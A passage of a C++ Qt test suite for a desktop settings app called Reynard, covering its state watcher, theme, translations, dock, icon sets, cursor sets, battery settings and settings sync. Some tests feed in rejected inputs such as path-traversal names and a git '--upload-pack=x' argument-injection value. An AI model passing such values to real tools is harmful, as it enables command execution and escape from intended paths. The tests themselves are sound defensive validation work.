        QVERIFY(lists.contains("jill"));
        QVERIFY(lists.contains("jillSettings"));

        // Something else beside a watched file is nothing.
        ids.clear();
        StateWatcher::resolve(rules, all, p.config + "/reynard/other.json", ids, lists);
        QVERIFY(ids.isEmpty());
    }

    void hyprlandAndPulseEventsNameTheirSettings() {
        const QStringList all{"keyboard.repeatRate", "desktop.borderSize", "sound.outputVolume", "display.mirror",
                              "notifications.doNotDisturb"};
        QStringList ids, lists;
        StateWatcher::resolveHyprEvent("configreloaded>>", all, {"desktop.borderSize"}, ids, lists);
        QVERIFY(ids.contains("keyboard.repeatRate"));
        QVERIFY(ids.contains("desktop.borderSize"));
        QVERIFY(!ids.contains("sound.outputVolume"));
        QVERIFY(lists.contains("monitors"));

        ids.clear();
        lists.clear();
        StateWatcher::resolveHyprEvent("workspace>>3", all, {}, ids, lists);
        QVERIFY(ids.isEmpty() && lists.isEmpty());
        StateWatcher::resolveHyprEvent("monitorremoved>>HDMI-A-1", all, {}, ids, lists);
        QCOMPARE(lists, QStringList{"monitors"});

        ids.clear();
        lists.clear();
        StateWatcher::resolvePulseEvent("Event 'change' on sink-input #12", all, ids, lists);
        QVERIFY(ids.isEmpty());
        StateWatcher::resolvePulseEvent("Event 'change' on sink #56", all, ids, lists);
        QCOMPARE(ids, QStringList{"sound.outputVolume"});
        QVERIFY(lists.contains("sinks"));
    }

    // Do Not Disturb turned on with a keybinding shows while the window is open.
    void backendShowsChangesMadeElsewhere() {
        QTemporaryDir dir;
        const Paths p = pathsIn(dir);
        QDir().mkpath(p.state + "/reynard/notifications");
        writeText(p.state + "/reynard/notifications/quiet.json", "{\"dnd\":false}");
        auto sys = std::make_shared<FakeSystem>();
        sys->answer("reynard-shell notifications isDnd", "off");
        Backend backend(std::make_shared<Store>(p, sys->exec()));
        backend.watch(false);
        backend.refresh("notifications.doNotDisturb");
        QTRY_COMPARE(backend.values().value("notifications.doNotDisturb"), QVariant(false));

        sys->answer("reynard-shell notifications isDnd", "on");
        // The shell writes beside the file and renames it over.
        writeText(p.state + "/reynard/notifications/quiet.json.tmp", "{\"dnd\":true}");
        QVERIFY(QFile::remove(p.state + "/reynard/notifications/quiet.json"));
        QVERIFY(QFile::rename(p.state + "/reynard/notifications/quiet.json.tmp",
                              p.state + "/reynard/notifications/quiet.json"));
        QTRY_COMPARE(backend.values().value("notifications.doNotDisturb"), QVariant(true));

        // And written in place.
        sys->answer("reynard-shell notifications isDnd", "off");
        writeText(p.state + "/reynard/notifications/quiet.json", "{\"dnd\":false}   ");
        QTRY_COMPARE(backend.values().value("notifications.doNotDisturb"), QVariant(false));
    }

    void sameListAgainChangesNothing() {
        QTemporaryDir dir;
        auto sys = std::make_shared<FakeSystem>();
        Backend backend(std::make_shared<Store>(pathsIn(dir), sys->exec()));
        QSignalSpy spy(&backend, &Backend::listsChanged);
        backend.load("configFiles");
        QTRY_VERIFY(backend.busy().isEmpty());
        QCOMPARE(spy.count(), 1);
        backend.load("configFiles");
        QTRY_VERIFY(backend.busy().isEmpty());
        QCOMPARE(spy.count(), 1);
    }

    void backendReportsFailures() {
        QTemporaryDir dir;
        auto sys = std::make_shared<FakeSystem>();
        sys->answers.insert("powerprofilesctl set balanced", ProcResult{true, 1, {}, "No permission"});
        sys->answer("powerprofilesctl get", "performance");
        Backend backend(std::make_shared<Store>(pathsIn(dir), sys->exec()));
        backend.set("power.profile", "balanced");
        QTRY_COMPARE(backend.message(), QString("No permission"));
        QTRY_COMPARE(backend.values().value("power.profile").toString(), QString("performance"));
        QVERIFY(!backend.canUndo());
    }

    // ---- Theme and language -------------------------------------------------------------------
    void themeFallsBack() {
        QTemporaryDir dir;
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#FFD60A"));
        QCOMPARE(theme.accentForeground(), QString("black"));
        QVERIFY(theme.dark());
        QCOMPARE(theme.textSize(), 12);
    }

    void themeReadsPaletteModeAndTextSize() {
        QTemporaryDir dir;
        writeText(dir.path() + "/theme/colors.toml", "mode = \"light\"\naccent = \"#112233\"\nbackground = \"#eff1f5\"\nbogus = \"nope\"\n");
        writeText(dir.path() + "/user-shell.toml", "[bar]\nbase-size = 99\n[font]\nbase-size = 15 # px\nopen = 7\n[motion] # mine\nopen = 160 # slow\nscale = 0.5\n");
        writeText(dir.path() + "/theme/shell.toml", "[motion]\nopen = 300\nclose = 40\n");
        writeText(dir.path() + "/motion.toml", "[motion]\nopen = 100\nclose = 80\nscale = 0.98\n[fast]\nopen = 1\n");
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#112233"));
        QCOMPARE(theme.accentForeground(), QString("white"));
        QVERIFY(!theme.dark());
        QCOMPARE(theme.colors().value("background").toString(), QString("#eff1f5"));
        QVERIFY(!theme.colors().contains("bogus"));
        QCOMPARE(theme.textSize(), 15);
        // The user's motion wins over the theme's, within what still works.
        QCOMPARE(theme.openDuration(), 160);
        QCOMPARE(theme.closeDuration(), 40);
        QCOMPARE(theme.closedScale(), 0.9);
    }

    void themeFollowsHyprlandRounding() {
        QTemporaryDir dir;
        const QString response = dir.filePath("response.json"), command = dir.filePath("hyprctl");
        writeText(command, "#!/bin/sh\ncat '" + response.toUtf8() + "'\n");
        QVERIFY(QFile::setPermissions(command, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner));
        writeText(response, "{\"int\":0}");
        Theme theme(dir.path(), nullptr, command);
        QCOMPARE(theme.radius(), 0);
        writeText(response, "{\"int\":6}");
        QTRY_COMPARE(theme.radius(), 6);
        QVERIFY(!theme.reduceMotion());
        writeText(response, "{\"option\": \"decoration:rounding\", \"int\": 4}\n\n\n{\"option\": \"animations:enabled\", \"bool\": false}\n");
        QTRY_COMPARE(theme.radius(), 4);
        QVERIFY(theme.reduceMotion());
        // An unreadable answer changes neither.
        writeText(response, "{\"option\": \"decoration:rounding\", \"int\": 5}\nno such option\n");
        QTRY_COMPARE(theme.radius(), 5);
        QVERIFY(theme.reduceMotion());
    }

    void translatorShowsEnglishPluralForms() {
        QTemporaryDir dir;
        writeText(dir.path() + "/en.json", R"({"%n hours": {"one": "%n hour", "other": "%n hours"}})");
        Translator translator(dir.path() + "/en.json");
        QCOMPARE(translator.translate("Main", "%n hours", nullptr, 1), QString("%n hour"));
        QCOMPARE(translator.translate("Main", "%n hours", nullptr, 2), QString("%n hours"));
        QCOMPARE(translator.translate("Main", "%n hours", nullptr, 0), QString("%n hours"));
        QVERIFY(translator.translate("Main", "Save").isNull());
    }

    static QString unescapeLiteral(QString s) {
        static const QRegularExpression codepoint("\\\\u\\{([0-9A-Fa-f]+)\\}");
        for (auto m = codepoint.match(s); m.hasMatch(); m = codepoint.match(s))
            s.replace(m.capturedStart(), m.capturedLength(), QString::fromUcs4(std::u32string(1, char32_t(m.captured(1).toUInt(nullptr, 16))).data(), 1));
        return s.replace("\\n", "\n").replace("\\\"", "\"").replace("\\'", "'").replace("\\\\", "\\");
    }

    // A counted string, qsTr("%n apps", "", n), reads "1 apps" unless
    // i18n/en.json gives its singular.
    void everyCountedStringHasEnglishForms() {
        const QJsonObject english = QJsonDocument::fromJson(readText(QStringLiteral(SRCDIR) + "/../src/i18n/en.json").toUtf8()).object();
        const QString lit = "\"((?:[^\"\\\\]|\\\\.)*)\"";
        const QRegularExpression counted("\\b(?:qsTr|tr)\\(\\s*" + lit + "\\s*,\\s*(?:\"[^\"]*\"|nullptr)\\s*,");
        static const QRegularExpression comment("(?m)^\\s*//.*$");
        QStringList missing;
        QDirIterator files(QStringLiteral(SRCDIR) + "/../src", {"*.qml", "*.cpp", "*.h"}, QDir::Files, QDirIterator::Subdirectories);
        while (files.hasNext()) {
            const QString text = readText(files.next()).remove(comment);
            for (auto it = counted.globalMatch(text); it.hasNext();)
                if (const QString key = unescapeLiteral(it.next().captured(1));
                    key.contains("%n") && !english.value(key).toObject().contains("one"))
                    missing << key;
        }
        missing.removeDuplicates();
        QVERIFY2(missing.isEmpty(), qPrintable("No English forms in en.json: " + missing.join(" | ")));
    }

    // ---- Reynard 4.6 features ---------------------------------------------------------
    void reynard46IconSetsDockAndRegionSettings() {
        QTemporaryDir dir;
        FakeSystem sys;
        // Icon sets: built-in Papercraft + user-added Custom Icons + Original.
        writeText(dir.path() + "/reynard/icons/papercraft/preview.png", "png");
        writeText(dir.path() + "/config/reynard/icons/custom-icons/preview.png", "png");
        sys.answer("reynard-icons-current", "Papercraft\n");
        sys.answer("reynard-icons-list", "Papercraft\nCustom Icons\nOriginal\n");
        // Dock visibility & background.
        sys.answer("reynard-dock visibility", "first-app\n");
        sys.answer("reynard-dock background", "glassy\n");
        // Region formats & edition.
        sys.answer("reynard-region-formats", "en-GB\n");
        sys.answer("reynard-region-formats list", "en-US\tEnglish (US)\t1,234.56 · 12/31/2026\nen-GB\tEnglish (UK)\t1,234.56 · 31/12/2026\n");
        sys.answer("reynard-region", "cn\n");
        sys.answer("reynard-device-keyboard-toprow", "fnkeys\n");
        // Stub executables so Store::launch finds them in m_paths.reynard/bin.
        for (const char *bin : {"reynard-launch-editor", "reynard-system", "reynard-restart-browser", "reynard-notification-run", "reynard-software-progress",
                                "reynard-launch-floating-terminal-with-presentation",
                                "reynard-security-fingerprint"}) {
            const QString p = dir.path() + "/reynard/bin/" + QString::fromUtf8(bin);
            writeText(p, "#!/bin/sh\n");
            QFile::setPermissions(p, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }

        Store store(pathsIn(dir), sys.exec());
        QStringList launched;
        store.setLauncher([&](const QString &prog, const QStringList &args) {
            launched << (QStringList{QFileInfo(prog).fileName()} + args).join(' ');
            return true;
        });

        // Icon sets list, set, install, remove.
        QCOMPARE(store.read("appearance.icons").toString(), QString("Papercraft"));
        const QVariantList icons = store.list("iconSets").toList();
        QCOMPARE(icons.size(), 3);
        QVERIFY(icons[0].toMap().value("current").toBool());
        QVERIFY(icons[0].toMap().value("stock").toBool());
        QVERIFY(!icons[0].toMap().value("custom").toBool());
        QVERIFY(icons[0].toMap().value("preview").toString().endsWith("/papercraft/preview.png"));
        QVERIFY(icons[1].toMap().value("custom").toBool());
        QVERIFY(!icons[1].toMap().value("stock").toBool());
        QVERIFY(icons[2].toMap().value("stock").toBool());
        QVERIFY(!icons[2].toMap().value("custom").toBool());
        QCOMPARE(store.write("appearance.icons", "Custom Icons"), QString());
        QVERIFY(sys.calls.contains("reynard-icons-set Custom Icons"));
        QVERIFY(!store.write("appearance.icons", "../evil").isEmpty());
        QCOMPARE(store.act("icons.install", {"https://github.com/someone/my-icons"}), QString());
        QVERIFY(sys.calls.contains("reynard-icons-install https://github.com/someone/my-icons"));
        QVERIFY(!store.act("icons.install", {"not-a-url"}).isEmpty());
        QCOMPARE(store.act("icons.remove", {"custom-icons"}), QString());
        QVERIFY(sys.calls.contains("reynard-icons-remove custom-icons"));
        QVERIFY(!store.act("icons.remove", {"papercraft"}).isEmpty());

        // Matching other apps to the set goes through Reynard's command, which
        // tells the shell and the titlebars; the flag alone would not.
        QCOMPARE(store.read("appearance.matchIcons").toBool(), false);
        QCOMPARE(store.write("appearance.matchIcons", true), QString());
        QVERIFY(sys.calls.contains("reynard-icons-match on"));
        sys.answer("reynard-icons-match skips", "org.gimp.GIMP\nDisk Usage\n");
        const QVariantList kept = store.list("iconMatch").toMap().value("kept").toList();
        QCOMPARE(kept.size(), 2);
        QCOMPARE(kept[1].toMap().value("id").toString(), QString("Disk Usage"));
        QCOMPARE(store.act("icons.keep", {"org.gimp.GIMP"}), QString());
        QVERIFY(sys.calls.contains("reynard-icons-match skip org.gimp.GIMP"));
        QCOMPARE(store.act("icons.match", {"Disk Usage"}), QString());
        QVERIFY(sys.calls.contains("reynard-icons-match unskip Disk Usage"));
        QVERIFY(!store.act("icons.keep", {"../evil"}).isEmpty());

        // Cursor sets: yours can be removed, the others can't.
        const QString kite = dir.path() + "/kite.png";
        writeText(kite, "png");
        sys.answer("reynard-cursors current", "Kite\n");
        sys.answer("reynard-cursors list --user", "Mine\n");
        sys.answer("reynard-cursors previews", ("Kite\t" + kite + "\t\nMine\t" + kite + "\tuser\n").toUtf8());
        const QVariantList cursors = store.list("cursorSets").toList();
        QCOMPARE(cursors.size(), 2);
        QVERIFY(cursors[0].toMap().value("current").toBool() && !cursors[0].toMap().value("custom").toBool());
        QVERIFY(cursors[1].toMap().value("custom").toBool());
        QVERIFY(!store.write("appearance.cursors", "../evil").isEmpty());
        QVERIFY(!store.act("cursors.install", {"--upload-pack=x"}).isEmpty());
        QCOMPARE(store.act("cursors.remove", {"Mine"}), QString());
        QVERIFY(!store.act("cursors.remove", {"Kite"}).isEmpty());

        // What the cursor does when shaken comes from one printout.
        sys.answer("reynard-cursors shake", "shake: on\nsize: 4.5\neffort: hard\n");
        QCOMPARE(store.read("appearance.cursorShake").toBool(), true);
        QCOMPARE(store.read("appearance.cursorShakeSize").toDouble(), 4.5);
        QCOMPARE(store.read("appearance.cursorShakeEffort").toString(), QString("hard"));
        QCOMPARE(store.write("appearance.cursorShakeSize", 3.0), QString());
        QVERIFY(sys.calls.contains("reynard-cursors shake size 3"));
        QVERIFY(!store.write("appearance.cursorEffect", "spin").isEmpty());
        sys.answer("reynard-cursors melt", "off\n");
        QCOMPARE(store.read("appearance.cursorMelt").toBool(), false);
        QCOMPARE(store.write("appearance.cursorMelt", true), QString());
        QVERIFY(sys.calls.contains("reynard-cursors melt on"));

        // Screensavers: picking one doesn't start it over the window.
        QDir().mkpath(dir.path() + "/config/reynard/screensavers/night-drive/.git");
        sys.answer("reynard-screensaver-current", "terminal-effects\n");
        sys.answer("reynard-screensaver-list", "terminal-effects\nnight-drive\n");
        const QVariantList savers = store.list("screensavers").toList();
        QCOMPARE(savers[1].toMap().value("name").toString(), QString("Night Drive"));
        QVERIFY(savers[1].toMap().value("custom").toBool() && savers[1].toMap().value("git").toBool());
        QCOMPARE(store.write("lock.screensaverName", "night-drive"), QString());
        QVERIFY(sys.calls.contains("reynard-screensaver-set night-drive --quiet"));
        QVERIFY(!store.act("screensaver.remove", {"terminal-effects"}).isEmpty());
        QVERIFY(!store.act("screensaver.remove", {"../night-drive"}).isEmpty());

        // Dock visibility/background & Clear bar default, plus shell.json fallbacks.
        QCOMPARE(store.read("desktop.dockVisibility").toString(), QString("first-app"));
        QCOMPARE(store.write("desktop.dockVisibility", "hidden"), QString());
        QVERIFY(sys.calls.contains("reynard-dock visibility hidden"));
        QCOMPARE(store.read("desktop.dockBackground").toString(), QString("glassy"));
        QCOMPARE(store.write("desktop.dockBackground", "none"), QString());
        QVERIFY(sys.calls.contains("reynard-dock background none"));
        QCOMPARE(store.read("appearance.barBackground").toString(), QString("none"));
        // Fallback to shell.json when reynard-dock produces no output (including legacy autohide).
        sys.answer("reynard-dock visibility", "");
        sys.answer("reynard-dock background", "");
        writeText(dir.path() + "/config/reynard/shell.json", R"({"dock":{"autohide":true,"background":"none"}})");
        QCOMPARE(store.read("desktop.dockVisibility").toString(), QString("hidden"));
        QCOMPARE(store.read("desktop.dockBackground").toString(), QString("none"));
        writeText(dir.path() + "/config/reynard/shell.json", R"({"dock":{"visibility":"always"}})");
        QCOMPARE(store.read("desktop.dockVisibility").toString(), QString("always"));
        QCOMPARE(store.read("desktop.dockBackground").toString(), QString("auto"));
        // The parts of the dock are on, and the magnification small, until shell.json says otherwise.
        QCOMPARE(store.read("desktop.dockMagnification").toInt(), 115);
        QCOMPARE(store.read("desktop.dockTrash").toBool(), true);
        writeText(dir.path() + "/config/reynard/shell.json", R"({"dock":{"visibility":"always","magnification":150,"trash":false}})");
        QCOMPARE(store.read("desktop.dockMagnification").toInt(), 150);
        QCOMPARE(store.read("desktop.dockTrash").toBool(), false);
        QCOMPARE(store.read("desktop.dockBadges").toBool(), true);
        QCOMPARE(store.write("desktop.dockMagnification", 135), QString());
        QVERIFY(sys.calls.contains("reynard-dock magnification 135"));
        QCOMPARE(store.read("desktop.dockSize").toInt(), 100);
        QCOMPARE(store.write("desktop.dockSize", 75), QString());
        QVERIFY(sys.calls.contains("reynard-dock size 75"));
        QCOMPARE(store.write("desktop.dockPreviews", false), QString());
        QVERIFY(sys.calls.contains("reynard-dock previews off"));
        // The launcher's parts follow its style until chosen, and again once
        // set to what the style has.
        QCOMPARE(store.read("desktop.launcherRecent").toBool(), true);
        QCOMPARE(store.read("desktop.launcherColumns").toString(), QString("auto"));
        writeText(dir.path() + "/config/reynard/shell.json", R"({"launcher":{"style":"drawer","columns":6,"recent":true}})");
        QCOMPARE(store.read("desktop.launcherCategories").toBool(), true);
        QCOMPARE(store.read("desktop.launcherColumns").toString(), QString("6"));
        QCOMPARE(store.write("desktop.launcherRecent", false), QString());
        QVERIFY(sys.calls.contains("reynard-launcher recent auto"));
        QCOMPARE(store.write("desktop.launcherCategories", false), QString());
        QVERIFY(sys.calls.contains("reynard-launcher categories off"));
        // Workspaces: how many show, and the layout and wallpaper of each.
        QCOMPARE(store.read("desktop.workspaceCount").toInt(), 5);
        QCOMPARE(store.write("desktop.workspaceCount", 8), QString());
        QVERIFY(sys.calls.contains("reynard-workspace count 8"));
        sys.answer("reynard-workspace layout 2", "orbit\n");
        writeText(dir.path() + "/config/reynard/shell.json", R"({"dock":{"visibility":"always"},"workspaces":{"wallpapers":{"3":"/pictures/a b.png"}}})");
        const QVariantList spaces = store.list("workspaces").toList();
        QCOMPARE(spaces.size(), 10);
        QCOMPARE(spaces[1].toMap().value("layout").toString(), QString("orbit"));
        QCOMPARE(spaces[0].toMap().value("layout").toString(), QString("default"));
        QCOMPARE(spaces[2].toMap().value("wallpaper").toString(), QString("/pictures/a b.png"));
        QCOMPARE(spaces[3].toMap().value("wallpaper").toString(), QString("default"));
        QVERIFY(!store.act("workspace.layout", {11, "orbit"}).isEmpty());
        QVERIFY(!store.act("workspace.layout", {1, "sideways"}).isEmpty());
        QCOMPARE(store.act("workspace.layout", {1, "grid"}), QString());
        QVERIFY(sys.calls.contains("reynard-workspace layout 1 grid"));
        // The dock page's Restore Defaults resets dock visibility and background.
        QCOMPARE(store.resetPane("dock"), QString());
        QVERIFY(sys.calls.contains("reynard-dock visibility first-app"));
        // Dock pinning/unpinning/ordering accepts spaces (e.g. "Game Vibes") and rejects unsafe ids.
        QCOMPARE(store.act("dock.pin", {"Game Vibes"}), QString());
        QVERIFY(sys.calls.contains("reynard-dock pin Game Vibes"));
        QCOMPARE(store.act("dock.unpin", {"Game Vibes"}), QString());
        QVERIFY(sys.calls.contains("reynard-dock unpin Game Vibes"));
        QCOMPARE(store.act("dock.order", {"folio", "Game Vibes"}), QString());
        QVERIFY(sys.calls.contains("reynard-dock pinned folio Game Vibes"));
        QVERIFY(!store.act("dock.pin", {"../evil"}).isEmpty());
        QVERIFY(!store.act("dock.pin", {"-flag"}).isEmpty());
        QVERIFY(!store.act("dock.pin", {"a/b"}).isEmpty());
        // Original icon set can never be removed even if a folder of that name exists.
        QDir().mkpath(dir.path() + "/config/reynard/icons/original");
        QVERIFY(!store.act("icons.remove", {"original"}).isEmpty());

        // Region formats, edition, AliDNS, keyboard top row.
        QCOMPARE(store.read("general.formats").toString(), QString("en-GB"));
        QCOMPARE(store.list("regionFormats").toList().size(), 2);
        QCOMPARE(store.write("general.formats", "default"), QString());
        QVERIFY(sys.calls.contains("reynard-region-formats default"));
        QVERIFY(!store.write("general.formats", "bad/format").isEmpty());
        QCOMPARE(store.write("network.dns", "AliDNS"), QString());
        QVERIFY(sys.calls.contains("reynard-dns AliDNS"));
        const QVariantMap sysInfo = store.list("system").toMap();
        QCOMPARE(sysInfo.value("region").toString(), QString("cn"));
        QVERIFY(sysInfo.value("iconExtras").toBool());
        sys.answer("reynard-hw-hybrid-gpu --mode", "smart\n");
        QCOMPARE(store.list("hardware").toMap().value("keyboardTopRow").toString(), QString("fnkeys"));
        QCOMPARE(store.read("display.gpuMode").toString(), QString("smart"));
        QCOMPARE(store.write("display.gpuMode", "integrated"), QString());
        QVERIFY(sys.calls.contains("reynard-device-gpu-hybrid integrated"));
        QVERIFY(!store.write("display.gpuMode", "bogus").isEmpty());

        // Launches: reynard-launch-editor, firmware, browser restart, password, fingerprint panel.
        QCOMPARE(store.act("edit", {"hyprland"}), QString());
        QVERIFY(launched.last().startsWith("reynard-launch-editor "));
        QCOMPARE(store.act("system.firmware", {}), QString());
        QVERIFY(sys.calls.contains("reynard-system firmware"));
        QCOMPARE(store.act("restart.browser", {}), QString());
        QCOMPARE(launched.last(), QString("reynard-restart-browser"));
        QCOMPARE(store.act("restart.clock", {}), QString());
        QCOMPARE(launched.last(), QString("reynard-notification-run clock"));
        QVERIFY(!store.act("restart.everything", {}).isEmpty());
        // What needs no answer stays out of a terminal.
        QCOMPARE(store.act("launch", {"themeUpdate"}), QString());
        QCOMPARE(launched.last(), QString("reynard-notification-run themes"));
        QCOMPARE(store.act("launch", {"fontRemove:maple"}), QString());
        QCOMPARE(launched.last(), QString("reynard-software-progress remove font-maple"));
        QVERIFY(store.act("launch", {"font:evil"}).contains("Unknown command"));
        QCOMPARE(store.act("launch", {"password"}), QString());
        QVERIFY(launched.last().contains("reynard-drive-password"));
        QVERIFY(launched.last().contains("--login"));
        QCOMPARE(store.act("launch", {"fingerprint"}), QString());
        QCOMPARE(launched.last(), QString("reynard-security-fingerprint"));
    }

    void reynard46BatteryChargeLimitAndGestures() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-battery-limit status", "on\n");
        sys.answer("reynard-battery-limit status --shell",
                   "state\ton\nsupported\t1\nmode\tthreshold\nend\t80\nstart\t75\n");
        Store store(pathsIn(dir), sys.exec());

        // Charge limit read/write, mixed/unsupported states, battery list parsing & machine-specific guard.
        QVERIFY(Store::isMachineSpecific("power.chargeLimit"));
        QCOMPARE(store.read("power.chargeLimit").toString(), QString("on"));
        const QVariantMap bat = store.list("battery").toMap();
        QVERIFY(bat.value("limitSupported").toBool());
        QCOMPARE(bat.value("limitState").toString(), QString("on"));
        QCOMPARE(bat.value("limitMode").toString(), QString("threshold"));
        QCOMPARE(bat.value("limitEnd").toInt(), 80);
        QCOMPARE(bat.value("limitStart").toInt(), 75);
        sys.answer("reynard-battery-limit status", "mixed\n");
        QCOMPARE(store.read("power.chargeLimit").toString(), QString("on"));
        sys.answer("reynard-battery-limit status", "unsupported\n");
        QVERIFY(!store.read("power.chargeLimit").isValid());
        sys.answer("reynard-battery-limit status --shell", "state\ton\nsupported\t1\nmode\tfirmware\n");
        const QVariantMap fwBat = store.list("battery").toMap();
        QVERIFY(fwBat.value("limitSupported").toBool());
        QCOMPARE(fwBat.value("limitMode").toString(), QString("firmware"));
        QVERIFY(!fwBat.contains("limitEnd"));
        QCOMPARE(store.write("power.chargeLimit", "once"), QString());
        QVERIFY(sys.calls.contains("reynard-battery-limit once"));
        QVERIFY(!store.write("power.chargeLimit", "fifty").isEmpty());

        // Touchpad gestures toggle (on by default; off writes disableDefaults; reset restores).
        QCOMPARE(store.read("trackpad.gestures"), QVariant(true));
        QCOMPARE(store.write("trackpad.gestures", false), QString());
        QCOMPARE(store.read("trackpad.gestures"), QVariant(false));
        QVERIFY(store.managedState().value("gestures").toObject().value("disableDefaults").toBool());
        bool foundManaged = false;
        for (const QVariant &v : store.list("managed").toList())
            if (v.toMap().value("kind") == "gesture" && v.toMap().value("key") == "disableDefaults")
                foundManaged = true;
        QVERIFY(foundManaged);
        QCOMPARE(store.resetPane("pointer"), QString());
        QCOMPARE(store.read("trackpad.gestures"), QVariant(true));
        QVERIFY(!store.list("storage").toMap().contains("bootBackend"));
        QVERIFY(!store.list("power").toMap().contains("hibernation"));
    }

    void reynard46SoftwareCatalogAndDefaultApps() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/reynard/reynard-menu.jsonc",
                  "{\n"
                  "  \"install.ai.desktop.claude\": {\"label\":\"Claude Desktop\",\"action\":\"c\",\"disabled\":\"reynard-cmd-present claude-desktop\"},\n"
                  "  \"remove.ai.desktop.claude\": {\"label\":\"Claude Desktop\",\"action\":\"rc\",\"when\":\"reynard-cmd-present claude-desktop\"},\n"
                  "  \"install.ai.cli.antigravity\": {\"label\":\"Antigravity\",\"action\":\"reynard-software install agy\",\"disabled\":\"reynard-cmd-present agy\"},\n"
                  "  \"remove.ai.cli.antigravity\": {\"label\":\"Antigravity\",\"action\":\"reynard-software remove agy\",\"when\":\"reynard-cmd-present agy\"},\n"
                  "  \"install.ai.cli.ollama\": {\"label\":\"Ollama\",\"action\":\"o\",\"disabled\":\"reynard-cmd-present ollama\"},\n"
                  "  \"remove.ai.cli.ollama\": {\"label\":\"Ollama\",\"action\":\"ro\",\"when\":\"reynard-cmd-present ollama\"},\n"
                  "  \"install.cli.github\": {\"label\":\"GitHub\",\"action\":\"g\",\"disabled\":\"reynard-cmd-present gh\"},\n"
                  "  \"remove.cli.github\": {\"label\":\"GitHub\",\"action\":\"rg\",\"when\":\"reynard-cmd-present gh\"},\n"
                  "  \"install.gaming.vibes\": {\"label\":\"Game Vibes\",\"action\":\"gv\"},\n"
                  "  \"remove.gaming.vibes\": {\"label\":\"Game Vibes Game\",\"action\":\"rgv\",\"when\":\"true\"}\n"
                  "}\n");
        sys.answerPrefix("bash -c", "i:agent.agy\ni:gaming.vibes\nlocal\npi\nagy\n");
        for (const char *cmd : {"nvim", "ladybird"}) {
            const QString p = dir.path() + "/bin/" + QString::fromUtf8(cmd);
            writeText(p, "#!/bin/sh\n");
            QFile::setPermissions(p, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }
        // A browser installed as a user Flatpak has no command on PATH.
        QDir().mkpath(dir.path() + "/data/flatpak/app/org.mozilla.firefox");
        const QByteArray oldPath = qgetenv("PATH"), oldData = qgetenv("XDG_DATA_HOME");
        qputenv("PATH", (dir.path() + "/bin").toUtf8());
        qputenv("XDG_DATA_HOME", (dir.path() + "/data").toUtf8());
        Store store(pathsIn(dir), sys.exec());
        QHash<QString, QVariantMap> items;
        for (const QVariant &v : store.list("software").toList())
            items.insert(v.toMap().value("key").toString(), v.toMap());
        const QVariantMap defaults = store.list("defaultApps").toMap();
        qputenv("PATH", oldPath);
        if (oldData.isNull())
            qunsetenv("XDG_DATA_HOME");
        else
            qputenv("XDG_DATA_HOME", oldData);

        QCOMPARE(QSet<QString>(items.keyBegin(), items.keyEnd()),
                 (QSet<QString>{"ai.claude", "ai.ollama", "agent.agy", "cli.github", "gaming.vibes"}));
        QCOMPARE(items["ai.claude"].value("label").toString(), QString("Claude Desktop"));
        QCOMPARE(items["agent.agy"].value("removeId").toString(), QString("remove.ai.cli.antigravity"));
        QVERIFY(!items["agent.agy"].value("dropRemove").toBool());
        QCOMPARE(items["cli.github"].value("category").toString(), QString("cli"));
        QVERIFY(items["gaming.vibes"].value("repeatable").toBool());
        QCOMPARE(defaults.value("editor").toStringList(), QStringList{"nvim"});
        QCOMPARE(defaults.value("browser").toStringList(), (QStringList{"firefox", "ladybird"}));
        QCOMPARE(defaults.value("agent").toStringList(), (QStringList{"local", "pi", "agy"}));
    }

    void reynard46SyncAndWatcherPaths() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        writeText(p.config + "/reynard/shell.json",
                  R"({"dock":{"pinned":["folio"],"position":"bottom","visibility":"hidden","background":"glassy"}})");
        QDir().mkpath(p.config + "/reynard/icons/my-icons");
        sys.answer("git -C " + p.config + "/reynard/icons/my-icons remote get-url origin",
                   "https://github.com/someone/my-icons.git\n");
        Store store(p, sys.exec());

        const QString snap = store.syncDir();
        QCOMPARE(store.writeSyncSnapshot(snap, {}, {}), QString());
        const QJsonObject dock = QJsonDocument::fromJson(readText(snap + "/desktop/shell.json").toUtf8()).object().value("dock").toObject();
        QCOMPARE(dock.value("visibility").toString(), QString("hidden"));
        QCOMPARE(dock.value("background").toString(), QString("glassy"));
        const QJsonArray icons = QJsonDocument::fromJson(readText(snap + "/icons.json").toUtf8()).array();
        QCOMPARE(icons.size(), 1);
        QCOMPARE(icons[0].toObject().value("slug").toString(), QString("my-icons"));
        // Remove locally so syncPlan schedules installing it.
        QDir(p.config + "/reynard/icons/my-icons").removeRecursively();
        QCOMPARE(store.syncPlan().value("icons").toList().size(), 1);
        // Legacy 4.5 dock.autohide in a synced shell.json is ignored by shellSubset.
        writeText(p.config + "/reynard/shell.json", R"({"dock":{"position":"bottom"}})");
        writeText(snap + "/desktop/shell.json", R"({"dock":{"position":"bottom","autohide":true}})");
        QVERIFY(!store.syncPlan().value("desktop").toStringList().contains("shell"));
        // Export excludes machine-specific power.chargeLimit and keeps new 4.6 settings.
        sys.answer("reynard-icons-current", "Arcade\n");
        sys.answer("reynard-region-formats", "en-DK\n");
        sys.answer("reynard-battery-limit status", "on\n");
        const QString exportFile = dir.path() + "/export46.json";
        QCOMPARE(store.act("settings.export", {exportFile}), QString());
        const QJsonObject exported = QJsonDocument::fromJson(readText(exportFile).toUtf8()).object().value("settings").toObject();
        QVERIFY(!exported.contains("power.chargeLimit"));
        QCOMPARE(exported.value("appearance.icons").toString(), QString("Arcade"));
        QCOMPARE(exported.value("general.formats").toString(), QString("en-DK"));
        QCOMPARE(exported.value("trackpad.gestures").toBool(), true);

        // StateWatcher rules for new 4.6 paths.
        const QList<WatchRule> rules = StateWatcher::rules(p);
        const QStringList all{"power.chargeLimit", "appearance.icons", "general.formats",
                              "desktop.dockVisibility", "desktop.dockBackground"};
        QStringList ids, lists;
        StateWatcher::resolve(rules, all, p.state + "/reynard/battery/limit", ids, lists);
        QVERIFY(ids.contains("power.chargeLimit"));
        QVERIFY(lists.contains("battery"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/reynard/icons/my-icons", ids, lists);
